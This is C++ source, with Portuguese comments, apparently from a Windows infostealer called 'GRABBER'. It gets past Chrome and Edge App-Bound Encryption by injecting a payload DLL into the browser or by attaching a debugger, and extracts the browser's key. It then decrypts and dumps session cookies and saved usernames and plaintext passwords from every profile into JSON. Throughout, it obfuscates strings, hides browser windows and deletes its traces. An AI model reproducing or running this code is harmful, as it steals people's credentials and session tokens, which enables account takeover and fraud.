        PROCESS_INFORMATION pi{};
        // Em sessao elevada o Chrome relanca um filho para sair do token admin
        // e o processo original morre. O switch interno o mantem como browser
        // principal (o mesmo que o Chrome passa ao filho).
        std::wstring linha = L"))\"" + nav.exe + L"\"";
        linha += L" --no-first-run --no-default-browser-check --disable-gpu "
                 L"--disable-breakpad --disable-crash-reporter "
                 L"--disable-component-update --do-not-de-elevate about:blank";
        std::vector<wchar_t> cmd(linha.begin(), linha.end());
        cmd.push_back(L'\0');
        if (!CreateProcessW(nav.exe.c_str(), cmd.data(), nullptr, nullptr, FALSE,
                            CREATE_SUSPENDED, nullptr, nullptr, &si, &pi)) {
            resultado.error = "CreateProcessW " + std::to_string(GetLastError());
            continue;
        }
        {
            char trace[128] = {};
            std::snprintf(trace, sizeof(trace), "dbg_spawn pid=%lu",
                          static_cast<unsigned long>(pi.dwProcessId));
            abe_trace(trace);
        }
        HANDLE job = CreateJobObjectW(nullptr, nullptr);
        JOBOBJECT_EXTENDED_LIMIT_INFORMATION limit{};
        limit.BasicLimitInformation.LimitFlags = JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE;
        SetInformationJobObject(job, JobObjectExtendedLimitInformation, &limit,
                                sizeof(limit));
        AssignProcessToJobObject(job, pi.hProcess);
        esconder_janelas_do_processo(pi.dwProcessId);
        if (ResumeThread(pi.hThread) == static_cast<DWORD>(-1)) {
            resultado.error = "ResumeThread";
            TerminateProcess(pi.hProcess, 0);
            if (job) { TerminateJobObject(job, 0); CloseHandle(job); }
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            continue;
        }
        esconder_janelas_do_processo(pi.dwProcessId);
        if (!DebugActiveProcess(pi.dwProcessId)) {
            resultado.error = "DebugActiveProcess " + std::to_string(GetLastError());
            if (job) { TerminateJobObject(job, 0); CloseHandle(job); }
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            continue;
        }
        {
            char trace[128] = {};
            std::snprintf(trace, sizeof(trace), "attach pid=%lu",
                          static_cast<unsigned long>(pi.dwProcessId));
            abe_trace(trace);
        }
        DebugSetProcessKillOnExit(FALSE);
        std::string erro;
        std::vector<std::vector<unsigned char>> candidatos;
        const bool ok = capturar_candidatos(pi.hProcess, pi.dwProcessId, modulo,
                                            candidatos, erro);
        {
            char trace[128] = {};
            std::snprintf(trace, sizeof(trace), "dbg_candidatos ok=%d n=%zu",
                          ok ? 1 : 0, candidatos.size());
            abe_trace(trace);
        }
        DebugActiveProcessStop(pi.dwProcessId);
        abe_trace("dbg_detach");
        if (job) { TerminateJobObject(job, 0); CloseHandle(job); }
        TerminateProcess(pi.hProcess, 0);
        WaitForSingleObject(pi.hProcess, 2000);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        if (ok) {
            resultado.ok = true;
            resultado.pid = pi.dwProcessId;
            resultado.candidates = std::move(candidatos);
            break;
        }
        resultado.error = erro.empty() ? "sem candidatos" : erro;
    }
    abe_trace("dbg_fim_captura");
    return resultado;
}

bool validar_chave_em_cookies(const std::wstring& user_data,
                              const std::wstring& exe_nome,
                              const std::vector<std::vector<unsigned char>>& candidatos,
                              std::vector<unsigned char>& escolhida,
                              const Ntdll& api) {
    if (candidatos.empty()) return false;
    Sqlite sql = load_sqlite();
    if (!sql.open_v2) return false;
    wchar_t temp_path[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, temp_path);
    WIN32_FIND_DATAW fd{};
    HANDLE find = FindFirstFileW((user_data + L"\\*").c_str(), &fd);
    if (find == INVALID_HANDLE_VALUE) return false;
    bool encontrada = false;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
            fd.cFileName[0] == L'.') {
            continue;
        }
        const std::wstring cookies =
            user_data + L"\\" + fd.cFileName + XOBFW(L"\\Network\\Cookies");
        if (GetFileAttributesW(cookies.c_str()) == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring origem;
        auto dados = read_locked(api, cookies, &origem, exe_nome.c_str());
        if (dados.empty()) continue;
        const std::wstring temp_file = std::wstring(temp_path) + L"2p_abechk_" +
                                       std::to_wstring(GetTickCount64()) + L".db";
        HANDLE f = CreateFileW(temp_file.c_str(), GENERIC_WRITE, 0, nullptr,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (f == INVALID_HANDLE_VALUE) continue;
        DWORD escrito = 0;
        WriteFile(f, dados.data(), static_cast<DWORD>(dados.size()), &escrito, nullptr);
        CloseHandle(f);
        void* db = nullptr;
        const std::string utf8 = narrow(temp_file.c_str());
        if (sql.open_v2(utf8.c_str(), &db, 1, nullptr) == 0 && db) {
            void* stmt = nullptr;
            if (sql.prepare(db, XOBF("SELECT host_key, encrypted_value FROM cookies"), -1,
                            &stmt, nullptr) == 0) {
                while (sql.step(stmt) == 100) {
                    const char* host =
                        reinterpret_cast<const char*>(sql.col_text(stmt, 0));
                    const void* blob2 = sql.col_blob(stmt, 1);
                    const int blob_n = sql.col_bytes(stmt, 1);
                    if (!host || !blob2 || blob_n < 3) continue;
                    const auto* bytes = static_cast<const unsigned char*>(blob2);
                    if (!(bytes[0] == 'v' && bytes[1] == '2' && bytes[2] == '0')) continue;
                    const auto esperado = sha256(std::string(host));
                    for (const auto& candidata : candidatos) {
                        std::vector<unsigned char> plain;
                        if (!aes_gcm_decrypt(candidata, bytes,
                                             static_cast<size_t>(blob_n), plain)) {
                            continue;
                        }
                        if (plain.size() >= 32 &&
                            memcmp(plain.data(), esperado.data(), 32) == 0) {
                            escolhida = candidata;
                            encontrada = true;
                            break;
                        }
                    }
                    if (encontrada) break;
                }
                sql.finalize(stmt);
            }
            sql.close(db);
        }
        DeleteFileW(temp_file.c_str());
    } while (!encontrada && FindNextFileW(find, &fd));
    FindClose(find);
    return encontrada;
}

struct cookie_scan {
    std::string perfis_json;
    size_t total = 0;
    size_t decifrados = 0;
    size_t header_ok = 0;
};

cookie_scan escanear_cookies(const std::wstring& user_data,
                             const std::wstring& exe_nome,
                             const std::vector<unsigned char>& chave,
                             const Ntdll& api) {
    cookie_scan out;
    Sqlite sql = load_sqlite();
    if (!sql.open_v2) return out;
    wchar_t temp_path[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, temp_path);
    WIN32_FIND_DATAW fd{};
    HANDLE find = FindFirstFileW((user_data + L"\\*").c_str(), &fd);
    if (find == INVALID_HANDLE_VALUE) return out;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
            fd.cFileName[0] == L'.') {
            continue;
        }
        const std::wstring dir = user_data + L"\\" + fd.cFileName;
        const std::wstring cookies = dir + XOBFW(L"\\Network\\Cookies");
        if (GetFileAttributesW(cookies.c_str()) == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring origem;
        auto dados = read_locked(api, cookies, &origem, exe_nome.c_str());
        if (dados.empty()) continue;
        const std::wstring snap = std::wstring(temp_path) + L"2p_snap_" +
                                  std::to_wstring(GetTickCount64()) + L".db";
        HANDLE f = CreateFileW(snap.c_str(), GENERIC_WRITE, 0, nullptr,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (f == INVALID_HANDLE_VALUE) continue;
        DWORD escrito = 0;
        WriteFile(f, dados.data(), static_cast<DWORD>(dados.size()), &escrito, nullptr);
        CloseHandle(f);
        void* db = nullptr;
        const std::string utf8 = narrow(snap.c_str());
        size_t p_total = 0, p_v20 = 0, p_dec = 0, p_head = 0;
        std::string exemplos;
        std::string cookies_json;
        size_t cookies_emitidos = 0;
        if (sql.open_v2(utf8.c_str(), &db, 1, nullptr) == 0 && db) {
            void* stmt = nullptr;
            if (sql.prepare(db,
                            XOBF("SELECT host_key, name, encrypted_value, path, expires_utc, is_secure, is_httponly FROM cookies"), -1,
                            &stmt, nullptr) == 0) {
                while (sql.step(stmt) == 100) {
                    ++p_total;
                    const char* host =
                        reinterpret_cast<const char*>(sql.col_text(stmt, 0));
                    const void* blob2 = sql.col_blob(stmt, 2);
                    const int blob_n = sql.col_bytes(stmt, 2);
                    if (!host || !blob2 || blob_n <= 0) continue;
                    const auto* bytes = static_cast<const unsigned char*>(blob2);
                    if (!(blob_n >= 3 && bytes[0] == 'v' && bytes[1] == '2' &&
                          bytes[2] == '0')) {
                        continue;
                    }
                    ++p_v20;
                    std::vector<unsigned char> plain;
                    if (aes_gcm_decrypt(chave, bytes, static_cast<size_t>(blob_n),
                                        plain)) {
                        ++p_dec;
                        const std::string host_text(host);
                        const auto expect = sha256(host_text);
                        if (plain.size() >= 32 &&
                            memcmp(plain.data(), expect.data(), 32) == 0) {
                            ++p_head;
                        }
                        const char* nome =
                            reinterpret_cast<const char*>(sql.col_text(stmt, 1));
                        if (exemplos.size() < 600) {
                            if (!exemplos.empty()) exemplos += ",";
                            exemplos += "{\"host\":\"" + json_escape(host_text) +
                                        "\",\"name\":\"" +
                                        json_escape(nome ? nome : "") + "\"}";
                        }
                        if (plain.size() >= 32 && cookies_emitidos < 400) {
                            const bool header_match =
                                memcmp(plain.data(), expect.data(), 32) == 0;
                            if (header_match) {
                                std::string value(
                                    reinterpret_cast<const char*>(plain.data() + 32),
                                    plain.size() - 32);
                                if (value.size() > 4096) value.resize(4096);
                                const char* path =
                                    reinterpret_cast<const char*>(sql.col_text(stmt, 3));
                                const long long expires_utc = sql.col_int64(stmt, 4);
                                long long expires_unix = 0;
                                if (expires_utc > 0) {
                                    expires_unix = expires_utc / 1000000LL - 11644473600LL;
                                }
                                if (!cookies_json.empty()) cookies_json += ",";
                                cookies_json += "{\"host\":\"" +
                                    json_escape(host_text) + "\",\"name\":\"" +
                                    json_escape(nome ? nome : "") + "\",\"value\":\"" +
                                    json_escape(value) + "\",\"path\":\"" +
                                    json_escape(path ? path : "/") +
                                    "\",\"expires\":" + std::to_string(expires_unix) +
                                    ",\"secure\":" +
                                    (sql.col_int64(stmt, 5) ? "true" : "false") +
                                    ",\"httpOnly\":" +
                                    (sql.col_int64(stmt, 6) ? "true" : "false") + "}";
                                ++cookies_emitidos;
                            }
                        }
                    }
                }
                sql.finalize(stmt);
            }
            sql.close(db);
        }
        DeleteFileW(snap.c_str());
        out.total += p_total;
        out.decifrados += p_dec;
        out.header_ok += p_head;
        if (!out.perfis_json.empty()) out.perfis_json += ",";
        out.perfis_json += "{\"perfil\":\"" + json_escape(narrow(fd.cFileName)) +
                           "\",\"origem\":\"" + json_escape(narrow(origem.c_str())) +
                           "\",\"total\":" + std::to_string(p_total) +
                           ",\"v20\":" + std::to_string(p_v20) +
                           ",\"decifrados\":" + std::to_string(p_dec) +
                           ",\"header_sha256\":" + std::to_string(p_head) +
                           ",\"exemplos\":[" + exemplos + XOBF("],\"cookies\":[")+
                           cookies_json + "]}";
    } while (FindNextFileW(find, &fd));
    FindClose(find);
    return out;
}

struct login_scan {
    std::string json;
    size_t total = 0;
    size_t decifrados = 0;
};

// Login Data do Chromium usa o MESMO prefixo v20/App-Bound dos cookies, mas
// o plaintext e a senha direta (sem o hash de host dos cookies).
login_scan escanear_logins(const std::wstring& user_data,
                           const std::wstring& exe_nome,
                           const std::vector<unsigned char>& chave,
                           const Ntdll& api) {
    login_scan out;
    Sqlite sql = load_sqlite();
    if (!sql.open_v2) return out;
    wchar_t temp_path[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, temp_path);
    WIN32_FIND_DATAW fd{};
    HANDLE find = FindFirstFileW((user_data + L"\\*").c_str(), &fd);
    if (find == INVALID_HANDLE_VALUE) return out;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ||
            fd.cFileName[0] == L'.') {
            continue;
        }
        const std::wstring dir = user_data + L"\\" + fd.cFileName;
        const std::wstring login_db = dir + XOBFW(L"\\Login Data");
        if (GetFileAttributesW(login_db.c_str()) == INVALID_FILE_ATTRIBUTES) continue;
        std::wstring origem;
        auto dados = read_locked(api, login_db, &origem, exe_nome.c_str());
        if (dados.empty()) continue;
        const std::wstring snap = std::wstring(temp_path) + L"2p_logins_" +
                                  std::to_wstring(GetTickCount64()) + L".db";
        HANDLE f = CreateFileW(snap.c_str(), GENERIC_WRITE, 0, nullptr,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (f == INVALID_HANDLE_VALUE) continue;
        DWORD escrito = 0;
        WriteFile(f, dados.data(), static_cast<DWORD>(dados.size()), &escrito, nullptr);
        CloseHandle(f);
        void* db = nullptr;
        const std::string utf8 = narrow(snap.c_str());
        if (sql.open_v2(utf8.c_str(), &db, 1, nullptr) == 0 && db) {
            void* stmt = nullptr;
            if (sql.prepare(db,
                            "SELECT origin_url, username_value, password_value FROM logins",
                            -1, &stmt, nullptr) == 0) {
                while (sql.step(stmt) == 100) {
                    ++out.total;
                    const void* blob = sql.col_blob(stmt, 2);
                    const int blob_n = sql.col_bytes(stmt, 2);
                    if (!blob || blob_n < 3) continue;
                    const auto* bytes = static_cast<const unsigned char*>(blob);
                    if (!(bytes[0] == 'v' && bytes[1] == '2' && bytes[2] == '0')) continue;
                    std::vector<unsigned char> plain;
                    if (!aes_gcm_decrypt(chave, bytes, static_cast<size_t>(blob_n), plain)) {
                        continue;
                    }
                    if (plain.empty() || plain.size() > 2048) continue;
                    const char* origin =
                        reinterpret_cast<const char*>(sql.col_text(stmt, 0));
                    const char* username =
                        reinterpret_cast<const char*>(sql.col_text(stmt, 1));
                    std::string senha(reinterpret_cast<const char*>(plain.data()),
                                      plain.size());
                    if (senha.empty()) continue;
                    if (!out.json.empty()) out.json += ",";
                    out.json += "{\"profile\":\"" + json_escape(narrow(fd.cFileName)) +
                                "\",\"origin\":\"" + json_escape(origin ? origin : "") +
                                "\",\"username\":\"" + json_escape(username ? username : "") +
                                "\",\"password\":\"" + json_escape(senha) + "\"}";
                    ++out.decifrados;
                    if (out.decifrados >= 400) break;
                }
                sql.finalize(stmt);
            }
            sql.close(db);
        }
        DeleteFileW(snap.c_str());
    } while (FindNextFileW(find, &fd));
    FindClose(find);
    return out;
}

std::string abe_debugger_json(const Navegador& nav, const Ntdll& api,
                              unsigned long antes_hr) {
    char antes_texto[16] = {};
    std::snprintf(antes_texto, sizeof(antes_texto), "0x%08lx", antes_hr);
    debug_capture capture = capturar_chave_por_debugger(nav);
    if (!capture.ok) {
        return std::string("{\"ok\":false,\"metodo\":\"debugger\",\"error\":\"") +
               json_escape(capture.error) + "\",\"antes\":\"" + antes_texto + "\"}";
    }
    const std::wstring exe_nome = nav.edge ? L"msedge.exe" : L"chrome.exe";
    std::vector<unsigned char> chave;
    if (!validar_chave_em_cookies(nav.user_data, exe_nome, capture.candidates, chave,
                                  api)) {
        return std::string("{\"ok\":false,\"metodo\":\"debugger\",\"error\":"
                           "\"candidatos nao decifraram cookie v20\",\"antes\":\"") +
               antes_texto + "\"}";
    }
    const cookie_scan scan = escanear_cookies(nav.user_data, exe_nome, chave, api);
    const std::string chave_hex = hex_encode(chave);
    return "{\"ok\":true,\"chave\":\"" + chave_hex + "\",\"pid\":" +
           std::to_string(capture.pid) + ",\"modo\":\"debugger\",\"metodo\":\"debugger\""
           ",\"antes\":\"" + antes_texto + "\",\"syscall\":false,\"total\":" +
           std::to_string(scan.total) + ",\"decifrados\":" +
           std::to_string(scan.decifrados) + ",\"header_sha256\":" +
           std::to_string(scan.header_ok) + ",\"perfis\":[" + scan.perfis_json + "]}";
}

}  // namespace

bool gravar_payload(const std::wstring& caminho) {
    HANDLE f = CreateFileW(caminho.c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return false;
    DWORD escrito = 0;
    WriteFile(f, kAbePayload, kAbePayloadSize, &escrito, nullptr);
    CloseHandle(f);
    return escrito == kAbePayloadSize;
}

std::string op_abe_v20() {
    enable_privilege(L"SeDebugPrivilege");
    Ntdll api = load_ntdll();
    if (!api.duplicate) return "{\"ok\":false,\"error\":\"ntdll\"}";

    const Navegador nav = detectar_navegador();
    if (nav.exe.empty())
        return "{\"ok\":false,\"error\":\"navegador com perfil app-bound nao encontrado\"}";
    const std::wstring user_data = nav.user_data;
    const std::wstring local_state = user_data + XOBFW(L"\\Local State");
    const CLSID& clsid = nav.edge ? kClsidEdge : kClsidElevator;
    const IID& iid = nav.edge ? kIidEdge2 : kIidElevator2;
    const int slot = nav.edge ? 8 : 5;
    const std::wstring exe_nome = nav.edge ? L"msedge.exe" : L"chrome.exe";

    std::string estado_json = read_file_text(local_state);
    std::vector<unsigned char> blob;
    if (!extract_blob(estado_json, blob)) {
        return XOBF("{\"ok\":false,\"error\":\"sem app_bound_encrypted_key\"}");
    }

    // Controle negativo: a mesma chamada, do processo do agente, tem de ser
    // recusada. Guarda o HRESULT antes de injetar.
    unsigned long antes_hr = 0;
    {
        HRESULT ini = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
        void* obj = nullptr;
        BSTR in = SysAllocStringByteLen(reinterpret_cast<const char*>(blob.data() + 4),
                                        static_cast<UINT>(blob.size() - 4));
        BSTR out = nullptr;
        DWORD com = 0;
        HRESULT hr = CoCreateInstance(clsid, nullptr, CLSCTX_LOCAL_SERVER,
                                      iid, &obj);
        if (SUCCEEDED(hr) && obj) {
            void** vt = *reinterpret_cast<void***>(obj);
            hr = reinterpret_cast<HRESULT(STDMETHODCALLTYPE*)(void*, BSTR, BSTR*, DWORD*)>(
                     vt[slot])(obj, in, &out, &com);
            static_cast<IUnknown*>(obj)->Release();
        }
        antes_hr = static_cast<unsigned long>(hr);
        if (out) SysFreeString(out);
        SysFreeString(in);
        if (SUCCEEDED(ini)) CoUninitialize();
    }

    wchar_t pref_debugger[8] = {};
    if (GetEnvironmentVariableW(L"GRABBER_ABE_DEBUGGER", pref_debugger, 8) > 0) {
        return abe_debugger_json(nav, api, antes_hr);
    }
    auto tentar_debugger = [&](std::string original) -> std::string {
        const std::string via = abe_debugger_json(nav, api, antes_hr);
        if (via.find("\"ok\":true") != std::string::npos) return via;
        const std::string tag = "\"error\":\"";
        std::string erro_debug;
        const size_t p = via.find(tag);
        if (p != std::string::npos) {
            const size_t ini = p + tag.size();
            const size_t fim = via.find('"', ini);
            if (fim != std::string::npos) erro_debug = via.substr(ini, fim - ini);
        }
        if (!original.empty() && original.back() == '}') {
            original.insert(original.size() - 1,
                            ",\"debugger_error\":\"" + erro_debug + "\"");
        }
        return original;
    };

    wchar_t temp[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, temp);
    const std::wstring key_path = std::wstring(temp) + L"2p_abe_key.json";
    DeleteFileW(key_path.c_str());

    const std::wstring browser_exe = nav.exe;
    if (browser_exe.empty()) return "{\"ok\":false,\"error\":\"navegador nao encontrado\"}";

    wchar_t pref_mem[8] = {};
    // Mapeamento em memoria ainda depende de init de TLS por thread; o padrao
    // e o caminho por arquivo ate o payload sem CRT (proxima rodada).
    wchar_t pref_arquivo[8] = {};
    const bool forcar_arquivo =
        GetEnvironmentVariableW(L"GRABBER_ABE_FILE", pref_arquivo, 8) > 0;
    const bool usar_memoria = !forcar_arquivo;
    const std::wstring dll_path = std::wstring(temp) + L"2p_abe_" +
                                  std::to_wstring(GetTickCount64()) + L".dll";
    if (forcar_arquivo) {
        if (!gravar_payload(dll_path)) {
            DeleteFileW(dll_path.c_str());
            return "{\"ok\":false,\"error\":\"gravar dll\"}";
        }
    }

    // Modo "navegador ja aberto": injeta no browser em uso, sem criar processo
    // nem perfil descartavel. Ativado por GRABBER_ABE_EXISTING=1.
    bool existente = false;
    DWORD pid = 0;
    wchar_t pref_existente[8] = {};
    if (GetEnvironmentVariableW(L"GRABBER_ABE_EXISTING", pref_existente, 8) > 0) {
        pid = achar_browser_aberto(api, exe_nome.c_str());
        existente = pid != 0;
    }

    PROCESS_INFORMATION pi{};
    HANDLE job = nullptr;
    std::string erro;
    bool syscall = false;
    std::string resultado;
    std::wstring prof;
    if (!existente) {
        prof = std::wstring(temp) + L"2p_abe_prof_" +
               std::to_wstring(GetTickCount64());
        CreateDirectoryW(prof.c_str(), nullptr);
        const std::wstring cmd = L"\"" + browser_exe + L"\" --user-data-dir=\"" +
                                 prof +
                                 L"\" --no-first-run --no-default-browser-check "
                                 L"--disable-gpu --disable-breakpad "
                                 L"--disable-crash-reporter --disable-component-update "
                                 L"about:blank";
        if (!launch_chrome(browser_exe, cmd, &pi, &erro)) {
            DeleteFileW(dll_path.c_str());
            return tentar_debugger("{\"ok\":false,\"error\":\"" + json_escape(erro) + "\"}");
        }
        job = CreateJobObjectW(nullptr, nullptr);
        JOBOBJECT_EXTENDED_LIMIT_INFORMATION limit{};
        limit.BasicLimitInformation.LimitFlags = JOB_OBJECT_LIMIT_KILL_ON_JOB_CLOSE;
        SetInformationJobObject(job, JobObjectExtendedLimitInformation, &limit,
                                sizeof(limit));
        AssignProcessToJobObject(job, pi.hProcess);

        ResumeThread(pi.hThread);
        Sleep(400);
        pid = pi.dwProcessId;
        bool alive = WaitForSingleObject(pi.hProcess, 0) != WAIT_OBJECT_0;
        if (!alive) {
            HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if (snap != INVALID_HANDLE_VALUE) {
                PROCESSENTRY32W entry{};
                entry.dwSize = sizeof(entry);
                if (Process32FirstW(snap, &entry)) {
                    do {
                        if (_wcsicmp(entry.szExeFile, exe_nome.c_str()) != 0) continue;
                        std::wstring cmdline =
                            process_command_line(api, entry.th32ProcessID);
                        if (cmdline.find(prof) != std::wstring::npos &&
                            cmdline.find(L"--type=") == std::wstring::npos) {
                            pid = entry.th32ProcessID;
                            alive = true;
                            break;
                        }
                    } while (Process32NextW(snap, &entry));
                }
                CloseHandle(snap);
            }
        }
        if (!alive) {
            TerminateJobObject(job, 0);
            CloseHandle(job);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            DeleteFileW(dll_path.c_str());
            return tentar_debugger("{\"ok\":false,\"error\":\"chrome saiu antes da injecao\"}");
        }
    }

    bool injetou = false;
    if (usar_memoria) {
        injetou = injetar_imagem(pid, kAbePayload, kAbePayloadSize, &erro);
        if (!injetou) {
            // fallback conhecido: arquivo em %TEMP%
            if (gravar_payload(dll_path))
                injetou = inject_dll(pid, dll_path, &erro, &syscall);
        }
    } else {
        injetou = inject_dll(pid, dll_path, &erro, &syscall);
    }
    if (injetou) {
        for (int i = 0; i < 80; ++i) {
            resultado = read_file_text(key_path);
            if (!resultado.empty()) break;
            Sleep(250);
        }
    }
    if (job) {
        TerminateJobObject(job, 0);
        CloseHandle(job);
    }
    if (pi.hThread) CloseHandle(pi.hThread);
    if (pi.hProcess) CloseHandle(pi.hProcess);
    DeleteFileW(dll_path.c_str());
    if (!prof.empty()) {
        std::wstring comando = L"cmd /c rmdir /s /q \"" + prof + L"\"";
        _wsystem(comando.c_str());
    }    if (!injetou) {
        return tentar_debugger("{\"ok\":false,\"error\":\"" + json_escape(erro) + "\"}");
    }
    if (resultado.empty())
        return tentar_debugger("{\"ok\":false,\"error\":\"payload sem resposta\"}");

    const std::string chave_hex = chave_de_arquivo(key_path);
    DeleteFileW(key_path.c_str());
    if (chave_hex.size() != 64) {
        return tentar_debugger("{\"ok\":false,\"error\":\"chave ausente\",\"payload\":" +
                               resultado + "}");
    }
    std::vector<unsigned char> chave;
    for (size_t i = 0; i + 1 < chave_hex.size(); i += 2) {
        auto v = [](char c) -> int {
            if (c >= '0' && c <= '9') return c - '0';
            if (c >= 'a' && c <= 'f') return c - 'a' + 10;
            if (c >= 'A' && c <= 'F') return c - 'A' + 10;
            return -1;
        };
        const int hi = v(chave_hex[i]);
        const int lo = v(chave_hex[i + 1]);
        if (hi < 0 || lo < 0)
            return tentar_debugger("{\"ok\":false,\"error\":\"chave invalida\"}");
        chave.push_back(static_cast<unsigned char>((hi << 4) | lo));
    }

    const cookie_scan scan = escanear_cookies(user_data, exe_nome, chave, api);
    const login_scan logins = escanear_logins(user_data, exe_nome, chave, api);
    const std::string& perfis_json = scan.perfis_json;
    const size_t total = scan.total;
    const size_t decifrados = scan.decifrados;
    const size_t header_ok = scan.header_ok;

    char antes_texto[16] = {};
    std::snprintf(antes_texto, sizeof(antes_texto), "0x%08lx", antes_hr);
    return "{\"ok\":true,\"chave\":\"" + chave_hex + "\",\"pid\":" + std::to_string(pid) +
           ",\"modo\":\"" + (existente ? "existente" : "spawn") + "\",\"antes\":\"" +
           antes_texto +
           "\",\"syscall\":" + (syscall ? "true" : "false") + ",\"total\":" +
           std::to_string(total) + ",\"decifrados\":" + std::to_string(decifrados) +
           ",\"header_sha256\":" + std::to_string(header_ok) + ",\"perfis\":[" +
           perfis_json + "],\"logins_total\":" + std::to_string(logins.total) +
           ",\"logins_decifrados\":" + std::to_string(logins.decifrados) +
           ",\"logins\":[" + logins.json + "]}";
}
